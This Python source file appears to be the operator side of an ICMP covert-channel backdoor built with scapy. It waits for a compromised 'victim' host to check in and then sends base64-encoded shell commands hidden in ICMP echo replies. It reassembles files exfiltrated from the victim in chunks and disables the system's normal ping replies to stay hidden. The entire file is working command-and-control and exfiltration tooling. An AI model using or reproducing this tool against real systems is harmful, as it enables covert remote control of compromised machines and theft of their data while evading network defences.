from scapy.all import sr,IP,ICMP,Raw,sniff,send
import threading
import time
import base64
import os

ICMP_ID = int(13170)
TTL = int(64)
DESTINATION_IP = "10.1.0.114"
INTERFACE = "enp8s0f1"
START_MSG = "IMREADY"
victim_ip = ""

file_buffer = ""
file_name = ""

def Base64Encode(sinput):
    sinput_bytes = sinput.encode("ascii")
    sinput_encoded = base64.b64encode(sinput_bytes)
    return sinput_encoded
 
def Base64Decode(sinput):
    sinput_decoded = base64.b64decode(sinput).decode('ascii')
    return sinput_decoded


def data_parser(packet):
    global file_buffer,file_name
    try:
        payload = Base64Decode(packet[Raw].load)

        if payload.startswith("FILE:"):
            file_name = payload.split("FILE:", 1)[1]
            file_buffer =""
            print(f"Starting to receive file: {file_name}")
        elif payload.startswith("CHUNK"):
            data = payload.split("CHUNK:", 1)[1]
            file_buffer +=  data
        elif payload.startswith("EOF"):
            write_file(file_name,file_buffer)
            file_buffer =""
            file_name =""
        else:
            print(payload)
    except Exception as e:
        print(f"Error in data handle: {str(e)}")

   



def write_file(filename,file_buffer):
    print("Writing file...")
    safe_name = os.path.basename(filename)
    with open(f"{safe_name}", "w") as f:
        f.write(file_buffer)
    
    print("Finished data transfer... check the folder")

    
   
    
def commandor():
    global victim_ip
    while True:
        if victim_ip:
            icmpshell=input("shell:")
            icmpshell = Base64Encode(icmpshell)
            packet = (IP(dst=victim_ip, ttl=TTL)/ICMP(type=0,id=ICMP_ID)/Raw(load=icmpshell))
            sr(packet,timeout=0,verbose=0)
            time.sleep(0.5)
        else:
            pass
    
def read_reply(packet):
    
    global victim_ip
    if packet[ICMP].type == 8 and packet[Raw].load:
        decoded = Base64Decode(packet[Raw].load)
        if decoded == START_MSG:
            victim_ip = packet[IP].src
            print(victim_ip)
        else:
            data_parser(packet)

def sniffer():
    while True:
        print("Sniffing")
        sniff(prn=read_reply, filter="icmp", store="0")


def main():

    os.system('echo "1" >  /proc/sys/net/ipv4/icmp_echo_ignore_all')
    sniffing_thread = threading.Thread(target=sniffer)
    command_thread = threading.Thread(target=commandor)
    sniffing_thread.start()
    command_thread.start()

if __name__ == "__main__":
    main()

